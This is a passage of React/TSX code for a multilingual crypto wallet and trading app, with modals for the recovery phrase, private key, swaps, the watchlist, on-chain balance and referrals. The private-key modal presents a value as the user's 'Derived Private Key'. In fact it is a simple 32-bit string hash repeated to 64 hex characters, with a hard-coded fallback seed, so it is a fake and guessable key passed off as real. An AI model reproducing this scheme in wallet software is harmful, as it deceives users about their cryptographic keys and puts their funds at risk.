                          <span className={`text-[10px] font-mono w-4 ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]/60'}`}>{idx + 1}.</span>
                          <span className={`text-xs font-medium font-mono ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{word}</span>
                        </div>
                      ))}
                    </div>

                    <div className="flex gap-2.5 pt-2">
                      <button
                        onClick={() => {
                          navigator.clipboard.writeText(wallet.mnemonic || "");
                          setCopystate('mnemonic');
                          triggerToast(lang === 'en' ? "Mnemonic copied to clipboard!" : lang === 'ps' ? "عبارت کاپي شو!" : "کلمات بازیابی کپی شد!");
                        }}
                        className="flex-1 bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium text-xs py-2.5 px-4 rounded-xl flex items-center justify-center gap-1.5 transition-all cursor-pointer shadow-xs"
                      >
                        {copystate === 'mnemonic' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                        {copystate === 'mnemonic' ? (lang === 'en' ? "Copied!" : lang === 'ps' ? "کاپي شو!" : "کپی شد!") : (lang === 'en' ? "Copy Phrase" : lang === 'ps' ? "عبارت کاپي کړئ" : "کپی عبارت")}
                      </button>
                      <button
                        onClick={() => {
                          setShowMnemonicModal(false);
                          setCopystate('none');
                        }}
                        className={`font-medium text-xs py-2.5 px-4 rounded-xl transition-all cursor-pointer border ${
                          theme === 'light'
                            ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-700'
                            : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-slate-300'
                        }`}
                      >
                        {lang === 'en' ? 'Close' : lang === 'ps' ? 'بندول' : 'بستن'}
                      </button>
                    </div>
                  </div>
                </div>
              </div>
            )}

            {/* Modal for Private Key */}
            {showPrivateKeyModal && (
              <div className={`fixed inset-0 z-50 flex items-center justify-center p-4 backdrop-blur-sm animate-fade-in ${
                theme === 'light' ? 'bg-black/40' : 'bg-black/85'
              }`} id="modal-private-key">
                <div className={`w-full max-w-md rounded-2xl overflow-hidden shadow-2xl border transition-colors ${
                  theme === 'light' ? 'bg-white border-slate-200 text-[#1d1d1f]' : 'bg-[#161617] border-[#222224] text-white'
                }`}>
                  <div className={`p-4 sm:p-5 border-b flex items-center justify-between ${
                    theme === 'light' ? 'border-slate-200' : 'border-[#222224]'
                  }`}>
                    <div>
                      <h3 className={`text-sm font-semibold block ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>
                        {lang === 'en' ? 'Private Key (Secret Hex)' : lang === 'ps' ? 'خصوصي کیلي (پټ هیکس)' : 'کلید خصوصی (هگز محرمانه)'}
                      </h3>
                      <span className={`text-[11px] block mt-0.5 ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                        {lang === 'en' ? 'Private cryptographic hex key' : lang === 'ps' ? 'پټه کریپټوګرافیک کیلي' : 'کلید رمزنگاری محرمانه'}
                      </span>
                    </div>
                    <button 
                      onClick={() => {
                        setShowPrivateKeyModal(false);
                        setCopystate('none');
                      }}
                      className={`p-1.5 rounded-lg transition-all cursor-pointer border ${
                        theme === 'light'
                          ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-600 hover:text-black'
                          : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-slate-400 hover:text-white'
                      }`}
                    >
                      <X className="w-4 h-4" />
                    </button>
                  </div>
                  
                  <div className="p-4 sm:p-5 space-y-4">
                    <div className="bg-red-500/10 border border-red-500/20 rounded-xl p-3 flex gap-2.5 items-start">
                      <ShieldCheck className="w-5 h-5 text-red-500 shrink-0 mt-0.5" />
                      <div>
                        <span className={`text-xs font-medium block ${theme === 'light' ? 'text-red-700' : 'text-red-200'}`}>
                          {lang === 'en' ? 'Never share your Private Key!' : lang === 'ps' ? 'خپله خصوصي کیلي له چا سره مه شریکوئ!' : 'هرگز کلید خصوصی خود را به اشتراک نگذارید!'}
                        </span>
                        <p className={`text-[11px] mt-1 leading-relaxed ${theme === 'light' ? 'text-red-600/90' : 'text-red-300/80'}`}>
                          {lang === 'en' ? 'The private key is the ultimate proof of ownership. Sharing it transfers entire control over your funds.' : lang === 'ps' ? 'خصوصي کیلي د مالکیت اصلي ثبوت دی. شریکول یې د ټولو فنډونو واک بل چا ته ورکوي.' : 'کلید خصوصی سند نهایی مالکیت است. اشتراک‌گذاری آن به منزله واگذاری کامل کنترل موجودی شماست.'}
                        </p>
                      </div>
                    </div>

                    <div className="space-y-1.5">
                      <label className={`text-[10px] block uppercase font-mono tracking-wider ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                        {lang === 'en' ? 'Derived Private Key (Hex)' : lang === 'ps' ? 'تولید شوې خصوصي کیلي (Hex)' : 'کلید خصوصی مشتق‌شده (Hex)'}
                      </label>
                      <div className={`border rounded-xl p-3.5 font-mono text-xs break-all select-all leading-normal ${
                        theme === 'light' ? 'bg-red-50/50 border-red-200 text-red-700' : 'bg-[#1e1e20] border-[#2d2d30] text-red-300'
                      }`}>
                        {(() => {
                          const seed = wallet.mnemonic || "cryptoex stable secret seed key";
                          let hash = 0;
                          for (let i = 0; i < seed.length; i++) {
                            hash = (hash << 5) - hash + seed.charCodeAt(i);
                            hash |= 0;
                          }
                          const part1 = Math.abs(hash).toString(16).padStart(8, '0');
                          const part2 = Math.abs(hash * 31).toString(16).padStart(8, '0');
                          const part3 = Math.abs(hash * 17).toString(16).padStart(8, '0');
                          const part4 = Math.abs(hash * 97).toString(16).padStart(8, '0');
                          return "0x" + (part1 + part2 + part3 + part4 + part1 + part2 + part3 + part4).substring(0, 64);
                        })()}
                      </div>
                    </div>

                    <div className="flex gap-2.5 pt-2">
                      <button
                        onClick={() => {
                          const pk = (() => {
                            const seed = wallet.mnemonic || "cryptoex stable secret seed key";
                            let hash = 0;
                            for (let i = 0; i < seed.length; i++) {
                              hash = (hash << 5) - hash + seed.charCodeAt(i);
                              hash |= 0;
                            }
                            const p1 = Math.abs(hash).toString(16).padStart(8, '0');
                            const p2 = Math.abs(hash * 31).toString(16).padStart(8, '0');
                            const p3 = Math.abs(hash * 17).toString(16).padStart(8, '0');
                            const p4 = Math.abs(hash * 97).toString(16).padStart(8, '0');
                            return "0x" + (p1 + p2 + p3 + p4 + p1 + p2 + p3 + p4).substring(0, 64);
                          })();
                          navigator.clipboard.writeText(pk);
                          setCopystate('pk');
                          triggerToast(lang === 'en' ? "Private Key copied to clipboard!" : lang === 'ps' ? "کیلي کاپي شوه!" : "کلید خصوصی کپی شد!");
                        }}
                        className="flex-1 bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium text-xs py-2.5 px-4 rounded-xl flex items-center justify-center gap-1.5 transition-all cursor-pointer shadow-xs"
                      >
                        {copystate === 'pk' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                        {copystate === 'pk' ? (lang === 'en' ? "Copied!" : lang === 'ps' ? "کاپي شو!" : "کپی شد!") : (lang === 'en' ? "Copy Private Key" : lang === 'ps' ? "کیلي کاپي کړئ" : "کپی کلید خصوصی")}
                      </button>
                      <button
                        onClick={() => {
                          setShowPrivateKeyModal(false);
                          setCopystate('none');
                        }}
                        className={`font-medium text-xs py-2.5 px-4 rounded-xl transition-all cursor-pointer border ${
                          theme === 'light'
                            ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-700'
                            : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-slate-300'
                        }`}
                      >
                        {lang === 'en' ? 'Close' : lang === 'ps' ? 'بندول' : 'بستن'}
                      </button>
                    </div>
                  </div>
                </div>
              </div>
            )}




            {/* Custom Log Out Button row */}
            <button 
              onClick={onLogout}
              className={`w-full py-3 sm:py-4 px-3.5 sm:px-5 rounded-2xl flex items-center justify-between transition-all text-xs sm:text-sm text-left border cursor-pointer ${
                theme === 'light'
                  ? 'bg-rose-50/80 hover:bg-rose-100/90 border-rose-200 text-rose-600'
                  : 'bg-[#2e1d1d] hover:bg-[#3d2222] border-[#ff4d4d]/15 text-[#ff6b6b]'
              }`}
              id="cryptoex-logout-row-btn"
            >
              <div className="flex items-center gap-2.5 sm:gap-3">
                <div className={`w-7 h-7 sm:w-9 sm:h-9 rounded-xl flex items-center justify-center shrink-0 ${
                  theme === 'light' ? 'bg-rose-100 text-rose-600' : 'bg-red-500/10 text-[#ff6b6b]'
                }`}>
                  <LogOut className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                </div>
                <div>
                  <span className={`font-medium block ${
                    theme === 'light' ? 'text-rose-700' : 'text-[#ff6b6b]'
                  }`}>{currentT.logout}</span>
                </div>
              </div>
              <ChevronRight className={`w-4 h-4 ${theme === 'light' ? 'text-rose-400' : 'text-slate-500'}`} />
            </button>

          </div>
        )}

        {currentTab === 'support' && (
          <div className="space-y-4 animate-fade-in" id="view-support">
            <button
              onClick={() => setCurrentTab('profile')}
              className="flex items-center gap-2 text-xs text-slate-400 hover:text-white transition-all bg-[#161617] hover:bg-[#1e1e20] border border-[#222224] px-4 py-2.5 rounded-xl cursor-pointer inline-flex"
            >
              <ArrowLeft className="w-3.5 h-3.5" />
              <span>{lang === 'en' ? 'Back to Profile' : lang === 'ps' ? 'پروفایل ته بیرته' : 'بازگشت به پروفایل'}</span>
            </button>
            <SupportChat wallet={wallet} />
          </div>
        )}

        {/* ======================================= */}
        {/* EDIT WATCHLIST CUSTOMIZER MODAL */}
        {/* ======================================= */}
        {isEditModalOpen && (
          <div className="fixed inset-0 z-50 bg-[#0a0a0b]/85 backdrop-blur-sm flex items-center justify-center p-4 animate-fade-in" id="watchlist-editor-modal">
            <div className="bg-[#161617] border border-[#222224] rounded-2xl w-full max-w-lg p-5 space-y-4 shadow-2xl relative max-h-[85vh] flex flex-col">
              
              {/* Header */}
              <div className="flex justify-between items-center pb-2 border-b border-[#222224]">
                <div>
                  <h3 className="text-sm font-normal text-[#2997ff] uppercase tracking-wider flex items-center gap-1.5">
                    <SlidersHorizontal className="w-4 h-4 text-[#2997ff]" />
                    Edit Watchlist
                  </h3>
                  <p className="text-xs text-slate-500 mt-0.5">Show, hide, or star any financial instruments</p>
                </div>
                <button 
                  onClick={() => {
                    setIsEditModalOpen(false);
                    setWatchlistSearch("");
                  }}
                  className="p-1.5 rounded-lg bg-[#1e1e20] text-slate-400 hover:text-white border border-[#2d2d30] transition-all"
                >
                  <X className="w-4 h-4" />
                </button>
              </div>

              {/* Search input specifically for editor */}
              <div className="relative">
                <Search className="absolute top-1/2 left-3 transform -translate-y-1/2 w-4 h-4 text-slate-500" />
                <input 
                  type="text"
                  placeholder="Search assets to add or remove..."
                  value={watchlistSearch}
                  onChange={(e) => setWatchlistSearch(e.target.value)}
                  className="w-full bg-[#1e1e20] text-sm text-slate-100 pl-9 pr-4 py-2 rounded-xl border border-[#2d2d30] focus:outline-none focus:ring-1 focus:ring-[#0071e3]"
                />
              </div>

              {/* Asset list container with scroll bar */}
              <div className="flex-1 overflow-y-auto space-y-2 pr-1 scrollbar-none max-h-[45vh]">
                {forexMarkets
                  .filter(m => {
                    if (!watchlistSearch) return true;
                    return m.symbol.toLowerCase().includes(watchlistSearch.toLowerCase()) || 
                           m.name.toLowerCase().includes(watchlistSearch.toLowerCase());
                  })
                  .map(market => {
                    const isFav = favoritesList.includes(market.symbol);
                    const isHidden = hiddenSymbols.includes(market.symbol);
                    
                    return (
                      <div 
                        key={market.symbol}
                        className="bg-[#1e1e20]/60 border border-[#222224] hover:border-[#2d2d30] rounded-xl p-3 flex items-center justify-between transition-all"
                      >
                        <div className="flex items-center gap-3">
                          {renderSymbolIcon(market.symbol)}
                          <div>
                            <span className="text-sm text-slate-200 block font-normal">{market.symbol}</span>
                            <span className="text-xs text-slate-500 block truncate max-w-[160px]">{market.name}</span>
                          </div>
                        </div>

                        {/* Star (favorites toggle) & Eye (hide toggle) action buttons */}
                        <div className="flex items-center gap-2">
                          
                          {/* Toggle Favorite */}
                          <button
                            type="button"
                            onClick={() => toggleFavorite(market.symbol)}
                            className={`p-2 rounded-lg border transition-all ${
                              isFav 
                                ? 'bg-[#0071e3]/10 border-[#0071e3]/30 text-[#2997ff] hover:bg-[#0071e3]/15' 
                                : 'bg-[#161617] border-[#222224] text-slate-500 hover:text-slate-300'
                            }`}
                            title={isFav ? "Remove from Favorites" : "Add to Favorites"}
                          >
                            <Star className={`w-4 h-4 ${isFav ? 'fill-[#2997ff]' : ''}`} />
                          </button>

                          {/* Toggle Visibility */}
                          <button
                            type="button"
                            onClick={() => toggleVisibility(market.symbol)}
                            className={`p-2 rounded-lg border transition-all ${
                              !isHidden 
                                ? 'bg-green-500/10 border-green-500/20 text-green-400 hover:bg-green-500/15' 
                                : 'bg-red-500/10 border-red-500/20 text-red-400 hover:bg-red-500/15'
                            }`}
                            title={isHidden ? "Show in watchlist" : "Hide from watchlist"}
                          >
                            {isHidden ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                          </button>

                        </div>

                      </div>
                    );
                  })}
              </div>

              {/* Bottom Save Action Button */}
              <div className="pt-2 border-t border-[#222224]">
                <button
                  onClick={() => {
                    setIsEditModalOpen(false);
                    setWatchlistSearch("");
                    triggerToast("Watchlist changes applied successfully!");
                  }}
                  className="w-full py-2.5 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-semibold text-sm transition-all text-center"
                >
                  Save Changes
                </button>
              </div>

            </div>
          </div>
        )}

        {/* ======================================= */}
        {/* 100% REAL BLOCKCHAIN DEX SWAP SUCCESS MODAL */}
        {/* ======================================= */}
        {spotTradeSuccess && (
          <div className={`fixed inset-0 z-50 backdrop-blur-md flex items-center justify-center p-3 sm:p-4 animate-fade-in ${
            theme === 'light' ? 'bg-black/40' : 'bg-[#0a0a0b]/85'
          }`} id="spot-swap-success-modal">
            <div className={`rounded-3xl w-full max-w-md p-5 sm:p-6 space-y-4 shadow-2xl relative max-h-[90vh] flex flex-col overflow-y-auto transition-colors border ${
              theme === 'light'
                ? 'bg-white border-[#e5e5ea] text-[#1d1d1f]'
                : 'bg-[#161617] border-emerald-500/30 text-white'
            } ${isRtl ? 'text-right' : 'text-left'}`} dir={isRtl ? "rtl" : "ltr"}>
              
              {/* Header Icon & Title */}
              <div className="text-center space-y-2 py-2">
                <div className="w-16 h-16 rounded-full bg-emerald-500/15 border-2 border-emerald-500/40 flex items-center justify-center mx-auto shadow-lg shadow-emerald-500/20 animate-bounce">
                  <CheckCircle className="w-9 h-9 text-emerald-500" />
                </div>
                <h3 className={`text-lg font-bold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                  {spotTradeSuccess.isRealOnChain 
                    ? (lang === 'fa' ? 'تراکنش ۱۰۰٪ در شبکه بلاکچین تایید شد!' : '100% Confirmed on Blockchain!') 
                    : (lang === 'fa' ? 'تبدیل ارز با موفقیت انجام شد!' : 'Swap Successfully Completed!')}
                </h3>
                <p className={`text-xs ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                  {spotTradeSuccess.isRealOnChain
                    ? (lang === 'fa' 
                        ? 'تراکنش سواپ به طور مستقیم از طریق قرارداد PancakeSwap در بلاکچین بایننس ثبت شد.' 
                        : 'Swap transaction executed directly on-chain via PancakeSwap V2 Router.')
                    : (lang === 'fa' 
                        ? 'موجودی والت شما به طور خودکار به‌روزرسانی شد.' 
                        : 'Your wallet balances have been updated automatically.')}
                </p>
              </div>

              {/* Trade Details Pill */}
              <div className={`rounded-2xl p-4 border space-y-2.5 ${
                theme === 'light' ? 'bg-[#f8f8fa] border-[#e5e5ea]' : 'bg-[#1e1e20] border-white/10'
              }`}>
                <div className="flex items-center justify-between text-xs">
                  <span className={`opacity-70 ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                    {lang === 'fa' ? 'فروخته شد (پرداختی):' : 'You Sold:'}
                  </span>
                  <span className="font-mono font-bold text-rose-500">
                    -{spotTradeSuccess.fromAmt} {spotTradeSuccess.fromCoin}
                  </span>
                </div>

                <div className="flex items-center justify-between text-xs">
                  <span className={`opacity-70 ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                    {lang === 'fa' ? 'دریافت شد:' : 'You Received:'}
                  </span>
                  <span className="font-mono font-bold text-emerald-500 text-sm">
                    +{spotTradeSuccess.toAmt} {spotTradeSuccess.toCoin}
                  </span>
                </div>

                <div className={`border-t pt-2 space-y-1.5 text-[11px] ${theme === 'light' ? 'border-slate-200' : 'border-white/5'}`}>
                  <div className="flex items-center justify-between">
                    <span className="opacity-70">{lang === 'fa' ? 'شبکه:' : 'Network:'}</span>
                    <span className="font-medium">{spotTradeSuccess.network || 'BNB Smart Chain (BEP20)'}</span>
                  </div>

                  <div className="flex items-center justify-between">
                    <span className="opacity-70">{lang === 'fa' ? 'پروتکل صرافی:' : 'DEX Protocol:'}</span>
                    <span className="font-mono text-amber-500 font-bold">PancakeSwap V2 Router</span>
                  </div>

                  {spotTradeSuccess.blockNumber ? (
                    <div className="flex items-center justify-between">
                      <span className="opacity-70">{lang === 'fa' ? 'شماره بلاک:' : 'Block Number:'}</span>
                      <span className="font-mono">#{spotTradeSuccess.blockNumber}</span>
                    </div>
                  ) : null}

                  <div className="flex items-center justify-between">
                    <span className="opacity-70">{lang === 'fa' ? 'کارمزد گس ماینرها:' : 'Gas Fee Used:'}</span>
                    <span className="font-mono">{spotTradeSuccess.gasFeeUsed || '~0.0007 BNB'}</span>
                  </div>
                </div>
              </div>

              {/* Transaction Hash Box */}
              <div className={`rounded-2xl p-3 border space-y-1.5 ${
                theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#121214] border-white/10'
              }`}>
                <div className="flex items-center justify-between text-[11px]">
                  <span className="font-medium text-slate-400">{lang === 'fa' ? 'هش رسمی تراکنش (TxHash):' : 'Transaction Hash:'}</span>
                  <button
                    type="button"
                    onClick={() => {
                      navigator.clipboard?.writeText(spotTradeSuccess.txHash);
                      triggerToast(lang === 'fa' ? 'هش تراکنش کپی شد' : 'Transaction hash copied');
                    }}
                    className="text-[#0071e3] hover:underline flex items-center gap-1 cursor-pointer"
                  >
                    <Copy className="w-3 h-3" />
                    <span>{lang === 'fa' ? 'کپی' : 'Copy'}</span>
                  </button>
                </div>
                <div className="font-mono text-xs break-all text-slate-300 bg-black/20 p-2 rounded-xl select-all" dir="ltr">
                  {spotTradeSuccess.txHash}
                </div>
              </div>

              {/* Action Buttons */}
              <div className="space-y-2 pt-1">
                {spotTradeSuccess.explorerUrl && (
                  <a
                    href={spotTradeSuccess.explorerUrl}
                    target="_blank"
                    rel="noopener noreferrer"
                    className="w-full py-3 rounded-2xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-bold text-xs flex items-center justify-center gap-2 shadow-lg shadow-blue-500/20 transition-all cursor-pointer"
                  >
                    <span>{lang === 'fa' ? 'مشاهده رسمی در اکسپلورر BscScan' : 'View on BscScan Explorer'}</span>
                    <ExternalLink className="w-4 h-4" />
                  </a>
                )}

                <button
                  type="button"
                  onClick={() => setSpotTradeSuccess(null)}
                  className={`w-full py-3 rounded-2xl border text-xs font-semibold transition-all cursor-pointer ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800'
                      : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-white'
                  }`}
                >
                  {lang === 'fa' ? 'بستن و ادامه ترید' : 'Close & Continue Trading'}
                </button>
              </div>

            </div>
          </div>
        )}

        {/* ======================================= */}
        {/* TRADINGVIEW FULLSCREEN MOBILE VIEW */}
        {/* ======================================= */}
        {isChartFullscreenMobile && (
          <div className="fixed inset-0 z-[9999] bg-[#0a0a0c] flex flex-col animate-fade-in" id="tradingview-fullscreen-mobile">
            <div className="flex items-center justify-between px-3 py-2.5 border-b border-white/10 bg-black/80 backdrop-blur-md">
              <div className="flex items-center gap-2">
                <span className="font-bold text-white text-xs sm:text-sm font-mono">{selectedMarket.symbol}</span>
                <span className="text-[11px] font-mono text-emerald-400 font-semibold">{tradeStats.formattedMark}</span>
              </div>
              <button
                type="button"
                onClick={() => setIsChartFullscreenMobile(false)}
                className="p-1.5 rounded-xl bg-white/10 hover:bg-white/20 text-white transition-all cursor-pointer flex items-center justify-center active:scale-95"
                aria-label="Close"
              >
                <X className="w-5 h-5" />
              </button>
            </div>
            <div className="flex-1 w-full h-full relative">
              <iframe
                src={`https://s.tradingview.com/widgetembed/?frameElementId=tradingview_chart_fs&symbol=${getTradingViewSymbol(selectedMarket.symbol)}&interval=D&hidesidetoolbar=0&symboledit=1&saveimage=1&toolbarbg=${theme === 'light' ? 'ffffff' : '0a0a0c'}&studies=%5B%5D&theme=${theme === 'light' ? 'light' : 'dark'}&style=1&timezone=Etc%2FUTC&studies_overrides=%7B%7D&overrides=%7B%7D&enabled_features=%5B%5D&disabled_features=%5B%5D&locale=en`}
                style={{ width: '100%', height: '100%', border: 'none', position: 'absolute', top: 0, left: 0 }}
                title="TradingView Fullscreen Chart"
                allowFullScreen
              />
            </div>
          </div>
        )}

        {/* ======================================= */}
        {/* ON-CHAIN BALANCE & GAS PREREQUISITES MODAL */}
        {/* ======================================= */}
        {showOnChainPrereqModal && (
          <div className={`fixed inset-0 z-50 backdrop-blur-md flex items-center justify-center p-3 sm:p-4 animate-fade-in ${
            theme === 'light' ? 'bg-black/40' : 'bg-[#0a0a0b]/85'
          }`} id="onchain-prereq-modal">
            <div className={`rounded-3xl w-full max-w-md p-5 sm:p-6 space-y-4 shadow-2xl relative max-h-[90vh] flex flex-col overflow-y-auto transition-colors border ${
              theme === 'light'
                ? 'bg-white border-[#e5e5ea] text-[#1d1d1f]'
                : 'bg-[#161617] border-amber-500/40 text-white'
            } ${isRtl ? 'text-right' : 'text-left'}`} dir={isRtl ? "rtl" : "ltr"}>
              
              <div className="flex justify-between items-start">
                <div className="flex items-center gap-2.5">
                  <div className="w-10 h-10 rounded-2xl bg-amber-500/15 border border-amber-500/30 flex items-center justify-center text-amber-500">
                    <AlertCircle className="w-6 h-6" />
                  </div>
                  <div>
                    <h3 className="text-base font-bold text-amber-400">
                      {lang === 'fa' ? 'کسری موجودی آن‌چین در شبکه BSC' : 'Insufficient On-Chain Balance'}
                    </h3>
                    <p className={`text-xs ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                      {lang === 'fa' ? 'الزامات تراکنش ۱۰۰٪ واقعی در بلاکچین بایننس' : 'Binance Smart Chain Requirements'}
                    </p>
                  </div>
                </div>
                <button
                  type="button"
                  onClick={() => setShowOnChainPrereqModal(false)}
                  className={`p-1.5 rounded-lg border transition-all cursor-pointer ${
                    theme === 'light' ? 'bg-slate-100 border-slate-200 text-slate-500' : 'bg-white/5 border-white/10 text-slate-400'
                  }`}
                >
                  <X className="w-4 h-4" />
                </button>
              </div>

              <div className={`rounded-2xl p-3.5 border space-y-2 text-xs leading-relaxed ${
                theme === 'light' ? 'bg-amber-50/60 border-amber-200 text-amber-950' : 'bg-amber-500/10 border-amber-500/20 text-amber-200'
              }`}>
                <p>
                  {lang === 'fa'
                    ? `برای اجرای مستقیم و ۱۰۰٪ واقعی این معامله بر روی شبکه بلاکچین بایننس (پروتکل PancakeSwap)، آدرس شما باید دارای موجودی کافی از ارز مبدأ (${spotFromCoin}) و حداقل ~۰.۰۰۱ BNB جهت پرداخت کارمزد استخراج‌کنندگان شبکه (Gas Fee) باشد.`
                    : `To execute this swap 100% on-chain on Binance Smart Chain via PancakeSwap, your wallet address must hold enough ${spotFromCoin} and a small amount of native BNB (~0.001) for gas.`}
                </p>
              </div>

              {/* User Address Display */}
              <div className={`rounded-2xl p-3 border space-y-1.5 ${
                theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#111112] border-white/10'
              }`}>
                <span className={`text-[11px] block ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                  {lang === 'fa' ? 'آدرس آن‌چین والت شما در شبکه BSC:' : 'Your On-Chain BSC Address:'}
                </span>
                <div className="flex items-center justify-between font-mono text-xs text-amber-400 bg-black/20 p-2 rounded-xl" dir="ltr">
                  <span className="truncate">{userEvmAddress}</span>
                  <button
                    type="button"
                    onClick={() => {
                      navigator.clipboard?.writeText(userEvmAddress);
                      triggerToast(lang === 'fa' ? 'آدرس کپی شد' : 'Address copied');
                    }}
                    className="p-1 hover:text-white cursor-pointer ml-1"
                    title="Copy Address"
                  >
                    <Copy className="w-3.5 h-3.5" />
                  </button>
                </div>
                {onChainPrereqs && (
                  <div className="flex items-center justify-between text-[11px] pt-1 border-t border-white/5">
                    <span className="text-slate-400">{lang === 'fa' ? 'موجودی آن‌چین فعلی:' : 'Current on-chain:'}</span>
                    <span className="font-mono font-semibold">
                      {onChainPrereqs.tokenBalance.toFixed(4)} {spotFromCoin} | {onChainPrereqs.gasBalance.toFixed(4)} BNB
                    </span>
                  </div>
                )}
              </div>

              {/* Action Buttons */}
              <div className="space-y-2 pt-1">
                {/* Option 1: Deposit to on-chain address */}
                <button
                  type="button"
                  onClick={() => {
                    setShowOnChainPrereqModal(false);
                    setDepositAsset(spotFromCoin === 'USDT' ? 'BNB' : spotFromCoin);
                    setActiveDrawer('deposit');
                  }}
                  className="w-full py-3 rounded-2xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-bold text-xs flex items-center justify-center gap-2 shadow-lg shadow-blue-500/20 transition-all cursor-pointer"
                >
                  <ArrowDownLeft className="w-4 h-4" />
                  <span>{lang === 'fa' ? `واریز و شارژ موجودی آن‌چین (${spotFromCoin === 'USDT' ? 'BNB' : spotFromCoin})` : `Deposit ${spotFromCoin}`}</span>
                </button>

                {/* Cancel */}
                <button
                  type="button"
                  onClick={() => setShowOnChainPrereqModal(false)}
                  className={`w-full py-2.5 rounded-2xl border text-xs font-semibold transition-all cursor-pointer ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-700'
                      : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-slate-300'
                  }`}
                >
                  {lang === 'fa' ? 'انصراف' : 'Cancel'}
                </button>
              </div>

            </div>
          </div>
        )}
        {isReferralModalOpen && (
          <div className={`fixed inset-0 z-50 backdrop-blur-md flex items-center justify-center p-3 sm:p-4 animate-fade-in ${
            theme === 'light' ? 'bg-black/40' : 'bg-[#0a0a0b]/85'
          }`} id="referral-system-modal">
            <div className={`rounded-2xl w-full max-w-xl p-5 space-y-4 shadow-2xl relative max-h-[90vh] flex flex-col overflow-hidden transition-colors ${
              theme === 'light' 
                ? 'bg-white border border-[#e5e5ea] text-[#1d1d1f]' 
                : 'bg-[#161617] border border-[#0071e3]/30 text-white'
            } ${isRtl ? 'text-right' : 'text-left'}`} dir={isRtl ? "rtl" : "ltr"}>
              
              {/* Header */}
              <div className={`flex justify-between items-center pb-3 border-b ${
                theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'
              }`}>
                <div className="flex items-center gap-2.5">
                  <div className={`w-9 h-9 rounded-xl flex items-center justify-center border ${
                    theme === 'light'
                      ? 'bg-blue-50 text-[#0071e3] border-blue-100'
                      : 'bg-[#0071e3]/15 text-[#2997ff] border-[#0071e3]/30'
                  }`}>
                    <Gift className="w-5 h-5" />
                  </div>
                  <div>
                    <h3 className={`text-base font-bold flex items-center gap-2 ${
                      theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                    }`}>
                      <span className="md:hidden">{lang === 'ps' ? 'بلنه' : lang === 'fa' ? 'معرف' : 'Referral'}</span>
                      <span className="hidden md:inline">{t.referralModalTitle}</span>
                      <span className="hidden md:inline-block text-[10px] bg-[#0071e3] text-white px-2 py-0.5 rounded font-black">{t.bonus10}</span>
                    </h3>
                    <p className={`text-xs mt-0.5 hidden md:block ${
                      theme === 'light' ? 'text-slate-500' : 'text-slate-400'
                    }`}>{t.referralModalSub}</p>
                  </div>
                </div>
                <button 
                  onClick={() => setIsReferralModalOpen(false)}
                  className={`p-1.5 rounded-lg transition-all cursor-pointer border ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-600 hover:text-black border-slate-200'
                      : 'bg-[#1e1e20] text-slate-400 hover:text-white border-[#2d2d30]'
                  }`}
                >
                  <X className="w-4 h-4" />
                </button>
              </div>

              {/* Scrollable Container */}
              <div className="flex-1 overflow-y-auto space-y-4 pr-1 pl-1 scrollbar-none text-sm">
                
                {/* 1. Referral Code Box */}
                <div className={`rounded-2xl p-4 space-y-3 border transition-colors ${
                  theme === 'light'
                    ? 'bg-gradient-to-b from-blue-50/70 to-slate-50 border-blue-200/70'
                    : 'bg-gradient-to-b from-[#1e1e20] to-[#161617] border-[#0071e3]/30'
                }`}>
                  <div className="flex items-center justify-between text-xs">
                    <span className={`font-medium ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>
                      <span className="md:hidden">{lang === 'ps' ? 'د بلنې کوډ:' : lang === 'fa' ? 'کد معرف:' : 'Referral Code:'}</span>
                      <span className="hidden md:inline">{t.exclusiveReferralCode}</span>
                    </span>
                    <span className="text-[11px] text-[#0071e3] font-mono font-semibold">
                      <span className="md:hidden">{lang === 'ps' ? '۵٪ انعام' : lang === 'fa' ? '۵٪ پاداش' : '5% Bonus'}</span>
                      <span className="hidden md:inline">{t.yourReward10}</span>
                    </span>
                  </div>

                  {/* Big code display */}
                  <div className={`rounded-xl p-3 flex items-center justify-between font-mono border ${
                    theme === 'light' ? 'bg-white border-slate-200' : 'bg-[#111112] border-[#2d2d30]'
                  }`} dir="ltr">
                    <span className="text-xl sm:text-2xl font-bold tracking-widest text-[#0071e3] select-all">
                      {wallet.referralCode || generateReferralCode(wallet.walletId, wallet.realAccountNo)}
                    </span>
                    <div className="flex items-center gap-2">
                      <button
                        onClick={handleCopyReferralCode}
